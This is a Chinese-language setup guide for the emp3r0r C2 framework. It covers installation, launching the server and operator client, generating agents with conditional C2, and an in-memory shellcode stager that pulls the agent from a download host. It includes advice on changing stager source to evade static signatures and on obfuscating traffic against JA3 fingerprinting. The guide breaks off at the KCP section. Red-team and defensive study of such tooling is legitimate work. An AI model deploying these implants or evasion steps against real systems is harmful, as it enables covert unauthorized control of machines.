# emp3r0r 入门指南

## 概述

**emp3r0r** 是一个 C2 框架，可以通过终端 UI 远程管理目标（agent）。
它支持多种安全通信传输机制。

**主要特点**：

- 安全传输：基于 TLS 的 HTTP2、Shadowsocks (TCP/UDP)、TOR、基于 Websocket 的 CDN。
- 跨平台：支持所有 CPU 架构的 Linux，Windows (386/amd64)。
- 灵活配置：可自定义安装路径、agent 生成和通信方式。

> [!TIP]
> **探索更多**：
> - [可自定义传输](Customizable-Transport-(zh‐CN).md)：详细了解 C2 路径和流量整形。
> - [模块](Modules-(zh‐CN).md)：了解可扩展的模块系统和 Linux BOF 支持。
> - [Linux Stager](Linux-Stager-(zh‐CN).md)：关于标准和 shellcode stager 的详细指南。
> - [终端 UI](Terminal-UI-(zh‐CN).md)：掌握 emp3r0r 控制台。

---

## 安装

### 选项 1：快速安装（推荐）

此脚本会自动下载最新版本，验证校验和，并安装依赖项。

```bash
curl -sL https://raw.githubusercontent.com/jm33-m0/emp3r0r/master/install.sh | bash
```

### 选项 2：从源码构建

如果您更喜欢从源码构建：

```bash
# 克隆仓库
git clone https://github.com/jm33-m0/emp3r0r.git
cd emp3r0r/core

# 构建并安装
# 这将安装依赖项（如 zig）并编译项目
./build.sh --install
```

### 选项 3：手动安装发布版

从 [emp3r0r releases](https://github.com/jm33-m0/emp3r0r/releases) 下载最新版本。

```bash
# 解压发布包
tar -I zstd -xvf emp3r0r.tar.zst
cd emp3r0r-build

# 安装
sudo ./build.sh --install-only
```

### 自定义安装

默认情况下，emp3r0r 安装到 `/usr/local/bin` 和 `/usr/local/lib/emp3r0r`。

要安装到自定义目录：

```bash
export PREFIX=/custom/path
./build.sh --install
```

### 启动 C2 UI

确保已安装 `tmux` 以查看终端 UI。首次运行时，会生成服务器证书，需要输入 C2 服务器的名称。

### 升级 C2 服务器

要升级 C2 服务器，请运行以下命令：

```bash
upgrade_cc
```

---

## 配置和运行 emp3r0r C2

### 1. 初始化服务器

运行服务器命令以设置 C2 监听器和操作员接口。您可以指定 C2 域名/IP、端口和要生成的操作员配置数量。

```bash
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

此命令将部署 emp3r0r，包含：

- 随机端口上的 HTTP2/TLS agent 监听器。
- WireGuard 操作员服务。
- 操作员 mTLS 服务器。

### 2. 作为操作员连接

服务器输出将提供连接命令。复制并在单独的终端（或 tmux 窗格）中运行它以连接客户端 UI。

如有必要，将 `<C2_PUBLIC_IP>` 替换为您的服务器 IP：

```bash
emp3r0r client --c2-port 12345 --server-wg-key 'key...' --c2-host your.domain.com
```

### 生成 Agent 可执行文件（启用条件 C2）

在控制台使用 `generate` 并设置指示器 URL + 非零等待窗口，只有当指示器在线时才连 C2。

```bash
# 在 emp3r0r 控制台
generate --type linux_executable --arch amd64 \
	--indicator https://example.com/ok.txt \
	--indicator-wait-min 60 --indicator-wait-max 180
```

- `--indicator`：agent 在连 C2 前轮询的 URL。
- `--indicator-wait-min/--indicator-wait-max`：随机回退区间；**wait-max 必须 > 0**，否则条件 C2 不生效。
- 可按需叠加 `--proxy`、`--cdn`、`--kcp` 等；更多见 `generate -h`。

生成的 agent 二进制保存在 `~/.emp3r0r`（默认工作区）。

### 3. 推荐执行方式：Shellcode Stager

在 Linux 目标上，强烈建议使用 **`shellcode_stager`** 以获得最佳隐蔽性。它完全在内存中加载 agent，避免留下磁盘痕迹。

**关键建议**：强烈建议用户在编译前**修改 stager 源代码**（位于 `core/modules/stager/` 和 `core/modules/shellcode_stager/`），以自定义行为并规避静态特征。

```bash
# 在 emp3r0r 控制台中
use shellcode_stager
set DOWNLOAD_HOST your.c2.ip
set DOWNLOAD_PORT 8080
run
```

有关使用和自定义 stager 的详细说明，请参阅 [Linux Stager](Linux-Stager-(zh‐CN).md) 页面。

---

## 通信方式

### 基于 TLS 的 HTTP2（默认 - 对抗 JA3 指纹识别）

默认启用基于 TLS 的 HTTP2 安全通信。

**对抗 JA3 指纹识别**：流量经过混淆，以避免被 SSL/TLS 客户端指纹识别技术（如 JA3）检测到。

### KCP
